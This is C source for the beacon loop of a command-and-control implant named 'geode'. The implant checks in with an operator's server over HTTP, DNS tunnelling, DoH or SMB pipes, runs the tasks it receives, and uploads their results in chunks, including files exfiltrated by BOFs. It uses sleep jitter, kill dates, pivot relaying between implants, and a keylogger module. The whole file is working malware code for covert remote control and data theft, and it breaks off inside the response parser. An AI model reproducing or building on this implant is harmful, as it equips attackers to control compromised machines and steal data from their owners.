/*
 * geode implant - main beacon loop.
 *
 * Cycle: check in (carrying any pending results) -> execute delivered tasks
 * -> queue results for the next check-in -> sleep sleep +/- jitter%.
 * Results are only dropped once the server has acknowledged the check-in
 * that carried them, so a flaky link does not lose task output.
 *
 * The check-in and the response are binary Halite wire frames (wire.h): a
 * 9-byte header plus a TLV record stream per direction. Pending results
 * are kept as self-contained serialized records (the WIRE_RES_* sub-TLV
 * stream, no outer wrapper), so building a body is a straight TLV append -
 * there is no document tree anywhere on this path.
 *
 * Configuration comes from the command line, but a payload built by the
 * server bakes the defaults in with -D defines (HALITE_HOST, HALITE_PORT,
 * HALITE_PAYLOAD_ID, and optionally HALITE_SLEEP / HALITE_JITTER /
 * HALITE_KILL_EPOCH); command-line arguments still override the baked
 * values. No environment variables are read anywhere.
 *
 * A server-built payload carries no agent identity: the FIRST check-in sends
 * the baked payload_id (plus the identity block) and the server registers the
 * agent, replying with its fresh agent_id/agent_key. Those are kept in memory
 * and ride every later check-in. Passing agent_id/agent_key on the command
 * line skips registration entirely.
 */

/* Compile-time payload config (the server-side payload builder passes -D flags). */
#ifndef HALITE_HOST
#define HALITE_HOST "127.0.0.1"
#endif
#ifndef HALITE_PORT
#define HALITE_PORT 3000
#endif
#ifndef HALITE_PAYLOAD_ID
#define HALITE_PAYLOAD_ID 0
#endif
#ifndef HALITE_AGENT_ID
#define HALITE_AGENT_ID ""
#endif
#ifndef HALITE_AGENT_KEY
#define HALITE_AGENT_KEY ""
#endif
#ifndef HALITE_SLEEP
#define HALITE_SLEEP 30
#endif
#ifndef HALITE_JITTER
#define HALITE_JITTER 20
#endif
/* DNS transport (HALITE_TRANSPORT="dns"): the zone check-in queries are
 * encoded under. host/port then name the nameserver queried directly. */
#ifndef HALITE_DNS_DOMAIN
#define HALITE_DNS_DOMAIN ""
#endif
/* DoH transport (HALITE_TRANSPORT="doh"): the full http(s) URL of the
 * RFC 8484 resolver endpoint check-in POSTs ride (host/port are still
 * emitted but unused by this transport; dns_domain names the zone the
 * tunnel queries are encoded under, same as the DNS transport). */
#ifndef HALITE_DOH_URL
#define HALITE_DOH_URL ""
#endif
/* SMB payloads carry a pipe path rather than a TCP host/port. Accept the
 * server's explicit pipe define while retaining HALITE_HOST as a fallback
 * for hand-built payloads and older builders. */
#ifndef HALITE_PIPE
#if defined(HALITE_PIPE_PATH)
#define HALITE_PIPE HALITE_PIPE_PATH
#elif defined(HALITE_SMB_PIPE)
#define HALITE_PIPE HALITE_SMB_PIPE
#elif defined(HALITE_PIPE_NAME)
#define HALITE_PIPE HALITE_PIPE_NAME
#else
#define HALITE_PIPE HALITE_HOST
#endif
#endif
/* Kill date (the server bakes the payload's kill_date in as UTC-midnight
 * epoch seconds): once the wall clock reaches it the implant exits cleanly.
 * 0 = no kill date. */
#ifndef HALITE_KILL_EPOCH
#define HALITE_KILL_EPOCH 0
#endif

#include "implant.h"
#include "keylog.h"
#include "pic_api.h"
#include "pic_alloc.h"
#include "pic_fmt.h"
#include "pivot.h"
#include "profile.h"
#include "sleep.h"
#include "tasks.h"
#include "transport.h"
#include "util.h"

#include <stdlib.h>
#include <string.h>

static implant_config g_cfg;

/* Server-supplied beacon timing is clamped on receipt AND on use: a
 * huge u32 sleep/jitter used to overflow the signed jitter product
 * (UB) and wrap the DWORD-millisecond conversion, collapsing the sleep
 * to the one-second floor. The caps keep every intermediate inside
 * int64 and the millisecond cast inside a DWORD. */
#define BEACON_SLEEP_MAX_SECONDS (30u * 24u * 3600u) /* 30 days */
#define BEACON_JITTER_MAX_PCT    1000u               /* 10x the base */

static int g_local_sleep = HALITE_SLEEP;
static int g_local_jitter = HALITE_JITTER;

/* Results waiting to be reported. Owned until an acked check-in. Each
 * entry is one self-contained serialized result record (the WIRE_RES_*
 * sub-TLV stream, without the outer CI_RESULT wrapper - see wire.h);
 * building a check-in wraps each one in its own CI_RESULT TLV. */
typedef struct {
    uint64_t task_id;
    uint8_t *rec;
    size_t   len;
} queued_result;

static queued_result *g_pending_results = NULL;
static size_t g_pending_count = 0;
static size_t g_pending_cap = 0;

/* What the LAST-BUILT check-in frame actually carried. The pending queue
 * is only cleared for the records the server acknowledged: a
 * fit-to-budget ladder that dropped trailing results (or clipped os_info
 * away) keeps those records queued for the next exchange instead of
 * freeing them as "delivered". Set by build_checkin_body / pending_put /
 * relay_put; consumed by clear_pending / pivot_ack_relays on ack. */
static size_t g_sent_results = 0;
static int g_sent_os_info = 0;
static uint64_t g_sent_relay_ids[PIVOT_MAX_SLOTS];
static size_t g_sent_relay_count = 0;

/* Identity (hostname, process, etc.) attached to check-ins. Collected at
 * startup so the first check-in initializes the agent record; re-collected
 * by sysinfo tasks. Cleared once the server acknowledges a check-in.
 * Holds the self-contained serialized os_info record (tag + u32 length +
 * sub-TLVs, exactly as build_identity produced it) and is re-emitted
 * verbatim on check-ins. */
static strbuf g_pending_os_info;

/*
 * Chunked result upload (docs/protocol.md): a result too big for ONE
 * exchange (a screenshot over DNS, say) is serialized once and sent in
 * RAW slices - one slice per check-in - until the server has
 * reassembled the whole thing and ingested it. While an upload is active
 * each check-in carries ONLY identity + the next slice; the result stays
 * in the pending queue until the server's ack says "complete", so a lost
 * slice is simply re-sent (the server dedupes by offset).
 */
static struct {
    int       active;
    uint64_t  task_id;
    uint8_t  *rec;       /* full serialized result record, owned */
    size_t    rec_len;
    size_t    off;       /* next byte offset to send */
    size_t    last_take; /* bytes carried by the previous slice (ack resync) */
    int       no_ack;    /* consecutive answered-but-silent check-ins */
} g_upload = {0, 0, NULL, 0, 0, 0, 0};

/* Set once the server has ignored UPLOAD_ACK_GIVEUP upload check-ins in a
 * row (it does not carry upload acks - an older build). The clip path
 * then delivers results instead of looping forever on slices; an implant
 * restart retries chunked uploads (comment on the define). */
static int g_upload_unsupported = 0;

/* Clamps a server/baked sleep interval (seconds) into the sane range. */
static int sleep_seconds_clamp(uint32_t v)
{
    if (v > BEACON_SLEEP_MAX_SECONDS) {
        v = BEACON_SLEEP_MAX_SECONDS;
    }
    return v < 1 ? 1 : (int)v;
}

/* Clamps a server/baked jitter percentage. */
static int jitter_pct_clamp(uint32_t v)
{
    return v > BEACON_JITTER_MAX_PCT ? (int)BEACON_JITTER_MAX_PCT : (int)v;
}

static void sleep_with_jitter(int base, int jitter_pct)
{
    if (base < 1) {
        base = 1;
    }
    jitter_pct = jitter_pct_clamp((uint32_t)(jitter_pct < 0 ? 0 : jitter_pct));
    /* 64-bit intermediates: the signed base*jitter product used to be
     * able to overflow (UB) on server-supplied values, and the
     * millisecond conversion used to wrap. */
    int64_t span = (int64_t)base * jitter_pct / 100;
    int64_t extra = 0;
    if (span > 0) {
        /* rand() is 15-bit: fold two draws so the jitter range stays
         * uniform instead of skewing negative past 32767. */
        int64_t range = 2 * span + 1;
        unsigned long r = (unsigned long)rand() * 32768UL +
                          (unsigned long)rand();
        extra = (int64_t)(r % (unsigned long)range) - span;
    }
    int64_t total = (int64_t)base + extra;
    if (total < 1) {
        total = 1;
    }
    /* The DWORD-millisecond cast: clamp before converting. */
    const int64_t ms_cap = 0xFFFFFFFFll / 1000;
    if (total > ms_cap) {
        total = ms_cap;
    }
    debug_log("sleeping %llds", (long long)total);
    sleep_current()->sleep_ms((DWORD)(total * 1000));
}

/* Copies *rec* (one serialized result record) into the pending queue. */
static void queue_result(uint64_t task_id, const uint8_t *rec, size_t len)
{
    if (g_pending_count == g_pending_cap) {
        size_t cap = g_pending_cap ? g_pending_cap * 2 : 8;
        queued_result *fresh =
            (queued_result *)xrealloc(g_pending_results, cap * sizeof(*fresh));
        if (!fresh) {
            return; /* queue full: this result is dropped, the caller's
                     * buffer is unaffected */
        }
        g_pending_results = fresh;
        g_pending_cap = cap;
    }
    uint8_t *copy = (uint8_t *)xmalloc(len ? len : 1);
    if (!copy) {
        return;
    }
    memcpy(copy, rec, len);
    queued_result *slot = &g_pending_results[g_pending_count++];
    slot->task_id = task_id;
    slot->rec = copy;
    slot->len = len;
}

/*
 * Re-emits the TLV stream at *rec* into *w*, clipping every value longer
 * than *max* down to *max* bytes and appending the "...[truncated]"
 * marker when the marker fits. Used to fit oversized records (result
 * strings/payloads, os_info fields) into a transport's request budget.
 */
static int wire_record_clip(wire_writer *w, const void *rec, size_t len,
                            size_t max)
{
    static const char marker[] = "...[truncated]";
    const size_t marker_len = sizeof(marker) - 1;
    wire_reader r;
    wire_reader_init(&r, rec, len);
    uint8_t tag;
    const void *val;
    size_t val_len;
    int rc;
    while ((rc = wire_next(&r, &tag, &val, &val_len)) > 0) {
        rc = 0; /* wire_next succeeded; below re-emits per record */
        if (val_len <= max) {
            rc = wire_put_tlv(w, tag, val, val_len);
            continue;
        }
        size_t keep = max >= marker_len ? max - marker_len : max;
        uint8_t *tmp = (uint8_t *)xmalloc(max ? max : 1);
        if (!tmp) {
            rc = -1;
            break;
        }
        memcpy(tmp, val, keep);
        if (max >= marker_len) {
            memcpy(tmp + keep, marker, marker_len);
        }
        rc = wire_put_tlv(w, tag, tmp, max);
        xfree(tmp);
    }
    return rc;
}

/* Envelope bytes reserved from the transport budget for an upload slice:
 * identity fields (agent_id <= 63 + agent_key <= 127 in TLVs, or a small
 * payload_id), the upload record's fixed TLV headers and the frame header,
 * plus margin. Unlike the old JSON wire the slices are RAW bytes (no base64
 * 4/3 inflation), so the slice size is the budget left over, not three
 * quarters of it - see build_upload_body, which computes it exactly. */
#define UPLOAD_RESERVE 320

/* After this many consecutive upload check-ins that the server ACKed but
 * left without an upload ack (it ignores them - an older build), stop
 * chunking for this process and let the clip path deliver results.
 * Process-lifetime: a restarted implant tries chunked uploads again, in
 * case the server was upgraded in the meantime. */
#define UPLOAD_ACK_GIVEUP 3

static void upload_free(void)
{
    xfree(g_upload.rec);
    memset(&g_upload, 0, sizeof(g_upload));
}

/*
 * Appends the identity TLVs. Once registered the frame carries agent_id
 * (the minted key rides along in the X-Agent-Key header on HTTP, and as
 * CI_KEY in-frame so the headerless DNS path authenticates from the
 * body); before that it carries the baked payload_id, which tells the
 * server to register this implant and hand back a fresh agent_id/key.
 */
static int identity_put(wire_writer *w)
{
    if (g_cfg.agent_id[0]) {
        if (wire_put_str(w, WIRE_CI_AGENT_ID, g_cfg.agent_id) != 0) {
            return -1;
        }
        if (g_cfg.agent_key[0] &&
            wire_put_str(w, WIRE_CI_KEY, g_cfg.agent_key) != 0) {
            return -1;
        }
    } else if (g_cfg.payload_id > 0) {
        if (wire_put_u64(w, WIRE_CI_PAYLOAD_ID, g_cfg.payload_id) != 0) {
            return -1;
        }
    }
    return 0;
}

/* os_info clip mode: re-emit the stored blob exactly as it is. */
#define OS_INFO_VERBATIM ((size_t)-1)

/*
 * Appends the pending os_info blob. clip == 0 omits it; OS_INFO_VERBATIM
 * re-emits it exactly as stored; any other value strips the stored
 * tag+len header and re-wraps the sub-TLVs with their values clipped to
 * *clip* bytes (the record must stay self-contained on the wire).
 */
static int os_info_put(wire_writer *w, size_t clip)
{
    if (!clip || !g_pending_os_info.len) {
        return 0;
    }
    if (clip != OS_INFO_VERBATIM && g_pending_os_info.len > 5 &&
        (uint8_t)g_pending_os_info.data[0] == WIRE_CI_OS_INFO) {
        if (wire_begin(w, WIRE_CI_OS_INFO) != 0 ||
            wire_record_clip(w, g_pending_os_info.data + 5,
                             g_pending_os_info.len - 5, clip) != 0 ||
            wire_end(w) != 0) {
            return -1;
        }
        return 0;
    }
    return wire_put_raw(w, g_pending_os_info.data, g_pending_os_info.len);
}

/*
 * Appends the pending state to *w: the os_info blob (see os_info_put) and
 * up to *keep* queued result records, each wrapped in its own CI_RESULT
 * TLV. rec_clip == 0 emits records verbatim; otherwise every value longer
 * than that is clipped (see wire_record_clip).
 */
static int pending_put(wire_writer *w, size_t rec_clip, size_t os_clip,
                       size_t keep)
{
    /* Record what this frame ACTUALLY carries: only these leading
     * records (and os_info, when emitted) may be cleared on ack. */
    if (keep > g_pending_count) {
        keep = g_pending_count;
    }
    g_sent_results = keep;
    g_sent_os_info = 0;
    if (os_info_put(w, os_clip) != 0) {
        return -1;
    }
    if (os_clip && g_pending_os_info.len) {
        g_sent_os_info = 1;
    }
    for (size_t i = 0; i < keep && i < g_pending_count; i++) {
        const queued_result *qr = &g_pending_results[i];
        if (rec_clip == 0) {
            if (wire_put_tlv(w, WIRE_CI_RESULT, qr->rec, qr->len) != 0) {
                return -1;
            }
            continue;
        }
        if (wire_begin(w, WIRE_CI_RESULT) != 0 ||
            wire_record_clip(w, qr->rec, qr->len, rec_clip) != 0 ||
            wire_end(w) != 0) {
            return -1;
        }
    }
    return 0;
}

/*
 * Builds an upload-mode check-in frame: identity + the NEXT slice of the
 * in-flight upload. Returns a malloc'd frame (xfree), NULL on OOM or when
 * the budget cannot carry a slice at all (the caller then clips instead).
 */
static uint8_t *build_upload_body(size_t budget, size_t *out_len)
{
    /* Fixed overhead of the upload record beyond the slice itself: the
     * begin/end wrapper (tag + u32 len), UP_TASK_ID/UP_OFFSET/UP_TOTAL
     * (tag + u32 len + u64 each) and the UP_DATA TLV header (tag +
     * u32 len) around the slice. */
    const size_t upload_overhead = 5 + 13 + 13 + 13 + 5;

    size_t remaining = g_upload.rec_len - g_upload.off;
    if (!remaining) {
        g_upload.off = 0; /* wrapped: restart the upload from the top */
        remaining = g_upload.rec_len;
    }

    wire_writer w;
    wire_writer_init(&w);
    if (identity_put(&w) != 0) {
        xfree(w.buf);
        return NULL;
    }

    /* Exact slice size: what is left of the budget after the identity
     * TLVs (whose length varies with the baked agent_id/key), the upload
     * overhead and the frame header. No shrink-retry loop is needed -
     * the overhead is known, not estimated. */
    size_t slice;
    if (budget == 0) {
        slice = remaining; /* unlimited transport: the whole rest rides */
    } else if (budget > w.len + upload_overhead + WIRE_HEADER_LEN) {
        slice = budget - w.len - upload_overhead - WIRE_HEADER_LEN;
    } else {
        xfree(w.buf); /* identity alone eats the budget: clip instead */
        return NULL;
    }
    size_t take = remaining < slice ? remaining : slice;

    if (wire_begin(&w, WIRE_CI_UPLOAD) != 0 ||
        wire_put_u64(&w, WIRE_UP_TASK_ID, g_upload.task_id) != 0 ||
        wire_put_u64(&w, WIRE_UP_OFFSET, g_upload.off) != 0 ||
        wire_put_u64(&w, WIRE_UP_TOTAL, g_upload.rec_len) != 0 ||
        wire_put_bytes(&w, WIRE_UP_DATA, g_upload.rec + g_upload.off,
                       take) != 0 ||
        wire_end(&w) != 0) {
        xfree(w.buf);
        return NULL;
    }
    g_upload.last_take = take;

    size_t flen = 0;
    uint8_t *frame = wire_frame(WIRE_KIND_CHECKIN, w.buf, w.len, &flen);
    xfree(w.buf);
    if (!frame) {
        return NULL;
    }
    if (out_len) {
        *out_len = flen;
    }
    /* Percent math inline: debug_log compiles away in release builds, so
     * no helper variable may feed it. */
    debug_log("upload slice for task %llu: bytes %lu..%lu of %lu "
              "(%lu.%lu%%, frame %lu bytes)",
              (unsigned long long)g_upload.task_id,
              (unsigned long)g_upload.off,
              (unsigned long)(g_upload.off + take),
              (unsigned long)g_upload.rec_len,
              g_upload.rec_len
                  ? (unsigned long)(g_upload.off * 100 / g_upload.rec_len)
                  : 100,
              g_upload.rec_len
                  ? (unsigned long)(g_upload.off * 1000 /
                                    g_upload.rec_len % 10)
                  : 0,
              (unsigned long)flen);
    return frame;
}

/*
 * Picks the LARGEST queued result and starts a chunked upload of it. The
 * result stays queued until the server's ack confirms completion (the
 * server reassembles and ingests the whole thing).
 * Returns 0 when the queue is empty or on OOM.
 */
static int start_upload(void)
{
    if (g_pending_count == 0) {
        return 0;
    }
    size_t best = 0;
    for (size_t i = 1; i < g_pending_count; i++) {
        if (g_pending_results[i].len > g_pending_results[best].len) {
            best = i;
        }
    }
    const queued_result *qr = &g_pending_results[best];
    uint8_t *rec = (uint8_t *)xmalloc(qr->len ? qr->len : 1);
    if (!rec) {
        return 0;
    }
    memcpy(rec, qr->rec, qr->len);
    xfree(g_upload.rec);
    g_upload.rec = rec;
    g_upload.rec_len = qr->len;
    g_upload.task_id = qr->task_id;
    g_upload.off = 0;
    g_upload.last_take = 0;
    g_upload.active = 1;
    debug_log("result for task %llu (%lu bytes) exceeds the %s request "
              "budget: uploading it in slices",
              (unsigned long long)g_upload.task_id,
              (unsigned long)g_upload.rec_len, transport_current()->name);
    return 1;
}

/*
 * Removes a queued result once the server has reassembled and ingested its
 * uploaded copy (matched by task_id).
 */
static void drop_queued_result(uint64_t task_id)
{
    for (size_t i = 0; i < g_pending_count; i++) {
        if (g_pending_results[i].task_id != task_id) {
            continue;
        }
        xfree(g_pending_results[i].rec);
        for (size_t j = i + 1; j < g_pending_count; j++) {
            g_pending_results[j - 1] = g_pending_results[j];
        }
        g_pending_count--;
        return;
    }
}

/*
 * Applies the server's upload ack after an upload-mode check-in was
 * acknowledged. The server reports how many bytes it holds:
 *   complete       -> drop the queued result and end the upload;
 *   received != off-> lost/reordered ack: jump to the server's position
 *                    (it deduped, so nothing is double-counted);
 *   received == off-> the slice was not counted; re-send the same offset
 *                    on the next beacon;
 *   no ack at all  -> the server ignores uploads (older build): advance
 *                    optimistically, but give up after UPLOAD_ACK_GIVEUP
 *                    rounds and let the clip path deliver instead.
 */
static void apply_upload_ack(int have_ack, int complete, int have_received,
                             uint64_t received)
{
    if (!g_upload.active) {
        return;
    }
    if (have_ack) {
        g_upload.no_ack = 0;
        if (have_received) {
            if (received > g_upload.rec_len) {
                received = 0; /* nonsensical ack: restart the upload */
            }
            if (received != g_upload.off &&
                received != g_upload.off + g_upload.last_take) {
                /* Not the normal advance (slice counted): the ack was
                 * lost or reordered - log the jump. */
                debug_log("upload ack resync: sent %lu, server has %lu",
                          (unsigned long)g_upload.off,
                          (unsigned long)received);
            }
            g_upload.off = (size_t)received;
        }
    }
    if (complete) {
        debug_log("upload of %lu bytes for task %llu complete",
                  (unsigned long)g_upload.rec_len,
                  (unsigned long long)g_upload.task_id);
        drop_queued_result(g_upload.task_id);
        upload_free();
        return;
    }
    if (!have_ack) {
        /* The server acknowledged the check-in but carried no upload ack:
         * it ignores them (older build) or its response was truncated.
         * Advance optimistically by what we sent - a real server's
         * `received` resyncs us on the next ack if the bytes never
         * landed. If it never acks, stop chunking for this process and
         * let the clip path deliver results. */
        g_upload.no_ack++;
        if (g_upload.no_ack >= UPLOAD_ACK_GIVEUP) {
            debug_log("server ignored %d upload check-ins in a row; falling "
                      "back to a clipped result (restart the implant to "
                      "retry uploads)", g_upload.no_ack);
            g_upload_unsupported = 1;
            upload_free();
            return;
        }
        size_t next = g_upload.off + g_upload.last_take;
        g_upload.off = next >= g_upload.rec_len ? 0 : next;
    }
}

/*
 * Beacon->beacon pivot (docs/protocol.md "Pivoting"): QUEUED child frames
 * from a running pivot listener ride the check-in as CI_RELAY records
 * (REL_ID + the complete frame, header included) - but only those that
 * fit the exchange's REMAINING budget (budget == 0: unlimited transport,
 * bounded by PIVOT_RELAY_TOTAL_MAX so the parent's whole frame stays
 * under the server's 16 MiB raw-TCP body cap). A relay that does not fit
 * is skipped: it stays queued and rides the next check-in instead of
 * failing the parent's entire exchange. The frame buffers are
 * pivot-owned and copied into the body here; they survive until the
 * carrying check-in is acknowledged (pivot_ack_relays on ack, exactly
 * for the relay ids recorded here), so a failed send just re-rides.
 */
static int relay_put(wire_writer *w, size_t budget)
{
    pivot_relay_ref refs[PIVOT_MAX_SLOTS];
    size_t n = pivot_relay_refs(refs);
    /* One relay record: CI_RELAY begin (tag + u32 len) + REL_ID
     * (tag + u32 + u64) + the REL_FRAME TLV header (tag + u32) around
     * the complete child frame. */
    const size_t rec_overhead = 5 + 13 + 5;
    size_t limit = budget > 0 ? budget : PIVOT_RELAY_TOTAL_MAX;
    g_sent_relay_count = 0;
    for (size_t i = 0; i < n; i++) {
        size_t rec_len = rec_overhead + refs[i].len;
        if (w->len + rec_len + WIRE_HEADER_LEN > limit) {
            debug_log("pivot: relay %llu (%lu bytes) does not fit this "
                      "exchange; deferring to the next one",
                      (unsigned long long)refs[i].rel_id,
                      (unsigned long)refs[i].len);
            continue;
        }
        if (wire_begin(w, WIRE_CI_RELAY) != 0 ||
            wire_put_u64(w, WIRE_REL_ID, refs[i].rel_id) != 0 ||
            wire_put_bytes(w, WIRE_REL_FRAME, refs[i].frame, refs[i].len) != 0 ||
            wire_end(w) != 0) {
            return -1;
        }
        g_sent_relay_ids[g_sent_relay_count++] = refs[i].rel_id;
    }
    return 0;
}

/*
 * Builds the check-in request frame. Pending results and os_info are
 * DUPLICATED into the frame - the globals stay alive until the server
 * acknowledges the check-in, so a failed send never loses data.
 * Identity: see identity_put.
 *
 * Transports with a request limit (DNS): a result too big for one exchange
 * is uploaded in slices (see g_upload / build_upload_body) - *upload_mode*
 * reports that the frame is an upload slice. With no upload in flight and
 * the whole queue still oversized, result values fall back to clipping
 * ("...[truncated]"). HTTP is unlimited and never clips.
 *
 * final (the kill task's report-only check-in): never (re)start an upload
 * and carry the queue as a normal frame - an in-flight partial upload is
 * abandoned (the server dedupes uploads by offset, so a later restart
 * simply re-sends it).
 */
static uint8_t *build_checkin_body(size_t *out_len, int *upload_mode, int final)
{
    const implant_transport *tp = transport_current();
    size_t budget = tp->request_limit ? tp->request_limit() : 0;
    if (upload_mode) {
        *upload_mode = 0;
    }
    g_sent_results = 0;
    g_sent_os_info = 0;
    g_sent_relay_count = 0;

    /* An in-flight upload owns the exchange: identity + the next slice
     * only. os_info and the rest of the queue ride the next normal
     * check-in, once the server holds the whole result. A budget too
     * small for any slice falls back to the clip passes below. */
    if (g_upload.active) {
        if (final) {
            upload_free(); /* the final frame carries the queue verbatim */
        } else {
            size_t flen = 0;
            uint8_t *frame = build_upload_body(budget, &flen);
            if (frame) {
                if (upload_mode) {
                    *upload_mode = 1;
                }
                if (out_len) {
                    *out_len = flen;
                }
                return frame;
            }
            upload_free();
        }
    }

    /* First pass: everything, verbatim. */
    wire_writer w;
    wire_writer_init(&w);
    if (identity_put(&w) != 0 ||
        pending_put(&w, 0, OS_INFO_VERBATIM, g_pending_count) != 0) {
        xfree(w.buf);
        return NULL;
    }

    /* Oversized queue on a limited transport: start a chunked upload of
     * the largest pending result instead of clipping the message away -
     * the FULL result gets through, slice by slice. The clip/drop passes
     * below remain as the fallback for servers that never ack uploads
     * (g_upload_unsupported). The final (kill) frame never uploads. */
    if (!final && budget > 0 && w.len + WIRE_HEADER_LEN > budget &&
        !g_upload_unsupported && start_upload()) {
        size_t flen = 0;
        uint8_t *frame = build_upload_body(budget, &flen);
        if (frame) {
            xfree(w.buf);
            if (upload_mode) {
                *upload_mode = 1;
            }
            if (out_len) {
                *out_len = flen;
            }
            return frame;
        }
        upload_free();
    }

    /* Fit-to-budget passes for limited transports (DNS): clip result
     * values and os_info fields, then - if the frame still overshoots -
     * drop the os_info block, then trailing results, until it fits. */
    if (budget > 0 && w.len + WIRE_HEADER_LEN > budget) {
        /* The reserve covers the identity TLVs, the frame header and the
         * TLV headers the clip ladder re-adds; per_field is what ONE
         * clipped value of ONE record may carry (three per record:
         * stdout/stderr/data). */
        size_t reserved = 640;
        size_t avail = budget > reserved ? budget - reserved : 64;
        size_t per_field = g_pending_count > 0
                               ? (avail / g_pending_count) / 3
                               : avail;
        if (per_field < 16) {
            per_field = 16;
        }
        xfree(w.buf);
        wire_writer_init(&w);
        if (identity_put(&w) != 0 ||
            pending_put(&w, per_field, per_field * 2, g_pending_count) != 0) {
            xfree(w.buf);
            return NULL;
        }
        /* The os_info block goes next: it is re-collected by the next
         * sysinfo, and the globals stay alive (clear_pending only runs
         * on ack, and the server simply will not have seen it this
         * round). */
        if (w.len + WIRE_HEADER_LEN > budget && g_pending_os_info.len) {
            xfree(w.buf);
            wire_writer_init(&w);
            if (identity_put(&w) != 0 ||
                pending_put(&w, per_field, 0, g_pending_count) != 0) {
                xfree(w.buf);
                return NULL;
            }
        }
        /* Pathological queues: drop trailing results until the frame
         * fits. The dropped records STAY QUEUED (pending_put records
         * how many records the frame actually carries; clear_pending
         * frees only those on ack), so they ride the next exchange -
         * they are not silently deleted as "delivered". */
        size_t keep = g_pending_count;
        int dropped = 0;
        while (w.len + WIRE_HEADER_LEN > budget && keep > 0) {
            keep--;
            dropped++;
            xfree(w.buf);
            wire_writer_init(&w);
            if (identity_put(&w) != 0 ||
                pending_put(&w, per_field, 0, keep) != 0) {
                xfree(w.buf);
                return NULL;
            }
        }
        if (dropped > 0) {
            debug_log("deferred %d queued result(s) to the next exchange "
                      "to fit the %s budget",
                      dropped, tp->name);
        }
    }

    /* Beacon->beacon pivot: queued child frames ride the normal check-in
     * AFTER the fit-to-budget ladder (the ladder sizes the result
     * payload); relay_put appends only the relays that fit the budget
     * that is left and defers the rest to the next exchange. */
    if (relay_put(&w, budget) != 0) {
        xfree(w.buf);
        return NULL;
    }

    uint8_t *frame = wire_frame(WIRE_KIND_CHECKIN, w.buf, w.len, out_len);
    xfree(w.buf);
    return frame;
}

/* Drops the pending state the server ACTUALLY acknowledged: only the
 * leading g_sent_results records rode the acked frame (a fit-to-budget
 * ladder that deferred trailing results keeps them queued for the next
 * exchange) and os_info only when the frame carried it. */
static void clear_pending(void)
{
    size_t sent = g_sent_results;
    if (sent > g_pending_count) {
        sent = g_pending_count;
    }
    for (size_t i = 0; i < sent; i++) {
        xfree(g_pending_results[i].rec);
    }
    for (size_t i = sent; i < g_pending_count; i++) {
        g_pending_results[i - sent] = g_pending_results[i];
    }
    g_pending_count -= sent;
    g_sent_results = 0;
    if (g_sent_os_info) {
        sb_free(&g_pending_os_info);
    }
    g_sent_os_info = 0;
}

/* Serializes a task_result as the INNER record of a WIRE_CI_RESULT TLV
 * (docs/protocol.md): the WIRE_RES_* sub-TLV stream, no wrapper tag. */
static int result_to_record(const task_result *r, wire_writer *w)
{
    if (wire_put_u64(w, WIRE_RES_TASK_ID, r->task_id) != 0 ||
        wire_put_u8(w, WIRE_RES_STATUS, r->status) != 0) {
        return -1;
    }
    if (r->exit_code >= 0 &&
        wire_put_i32(w, WIRE_RES_EXIT, r->exit_code) != 0) {
        return -1;
    }
    if (r->stdout_str && wire_put_str(w, WIRE_RES_STDOUT, r->stdout_str) != 0) {
        return -1;
    }
    if (r->stderr_str && wire_put_str(w, WIRE_RES_STDERR, r->stderr_str) != 0) {
        return -1;
    }
    /* A BOF's exfiltrated file: the name rides next to the payload it
     * belongs to (RES_DATA below); the server basenames it into the
     * downloads row. */
    if (r->file_name &&
        wire_put_str(w, WIRE_RES_FILENAME, r->file_name) != 0) {
        return -1;
    }
    if (r->data && r->data_len &&
        wire_put_bytes(w, WIRE_RES_DATA, r->data, r->data_len) != 0) {
        return -1;
    }
    return 0;
}

/* The first server error of the process is surfaced on the console even
 * in release builds (a bare payload that only debug_logs it is a silent
 * black hole); later ones stay in the debug log. */
static int g_error_surfaced = 0;

/*
 * Parses the check-in response frame: beacon timing, the issued identity
 * (first check-in), dispatched tasks, upload acks and error strings.
 * Task records are copied out (wire_task_parse) so they outlive *resp;
 * the caller releases them with wire_task_free + xfree. Returns 0 on a
 * well-formed RESPONSE frame, -1 on anything else (fields already
 * applied stay applied). *error_out (may be NULL) receives 1 when the
 * frame carried an RS_ERROR record: the server's explicit failure
 * signal, which makes the check-in a NON-acknowledgement on every
 * transport (TCP/DNS carry no HTTP-like status - the raw frame alone
 * used to ack error frames and free results the server never took).
 */
static int handle_checkin_response(const transport_response *resp,
                                   wire_task **tasks_out, size_t *ntasks_out,
                                   int *error_out)
{
    if (tasks_out) {
        *tasks_out = NULL;
    }
    if (ntasks_out) {
        *ntasks_out = 0;
    }
    if (error_out) {
        *error_out = 0;
    }
    if (!resp || !resp->body) {
        return -1;
    }
    uint8_t kind;
    const void *body;
    size_t body_len;
    if (wire_frame_parse(resp->body, resp->body_len, &kind, &body,
                         &body_len) != 0 ||
        kind != WIRE_KIND_RESPONSE || body_len > IMPLANT_MAX_RESPONSE) {
        debug_log("malformed check-in response (%lu bytes)",
                  (unsigned long)resp->body_len);
        return -1;
    }

    char *new_id = NULL;
    char *new_key = NULL;
    int have_ack = 0;
    int ack_complete = 0;
    int ack_have_received = 0;
    uint64_t ack_received = 0;
    wire_task *tasks = NULL;
    size_t ntasks = 0;
    size_t tasks_cap = 0;

    wire_reader r;
    wire_reader_init(&r, body, body_len);
    uint8_t tag;
    const void *val;
    size_t val_len;
    int rc;
    while ((rc = wire_next(&r, &tag, &val, &val_len)) > 0) {
        rc = 0; /* wire_next succeeded; below records per-tag results */
        switch (tag) {
        case WIRE_RS_SLEEP: {
            uint32_t v;
            rc = wire_get_u32(val, val_len, &v);
            if (rc == 0) {
                g_local_sleep = sleep_seconds_clamp(v);
            }
            break;
        }
        case WIRE_RS_JITTER: {
            uint32_t v;
            rc = wire_get_u32(val, val_len, &v);
            if (rc == 0) {
                g_local_jitter = jitter_pct_clamp(v);
            }
            break;
        }
        case WIRE_RS_AGENT_ID:
            new_id = wire_dup_str(val, val_len);
            if (!new_id) {
                rc = -1;
            }
            break;
        case WIRE_RS_KEY:
            new_key = wire_dup_str(val, val_len);
            if (!new_key) {
                rc = -1;
            }
            break;
        case WIRE_RS_TASK: {
            wire_task t;
            if (wire_task_parse(val, val_len, &t) != 0) {
                debug_log("skipping a malformed task record");
                break;
            }
            if (ntasks == tasks_cap) {
                size_t cap = tasks_cap ? tasks_cap * 2 : 4;
                wire_task *fresh =
                    (wire_task *)xrealloc(tasks, cap * sizeof(*fresh));
                if (!fresh) {
                    wire_task_free(&t);
                    rc = -1;
                    break;
                }
                tasks = fresh;
                tasks_cap = cap;
            }
            tasks[ntasks++] = t;
            break;
        }
        case WIRE_RS_ACK: {
            /* Upload ack: status + received (the task_id field is
             * informational - the upload state machine keys off
             * g_upload itself). */
            uint8_t status = 0;
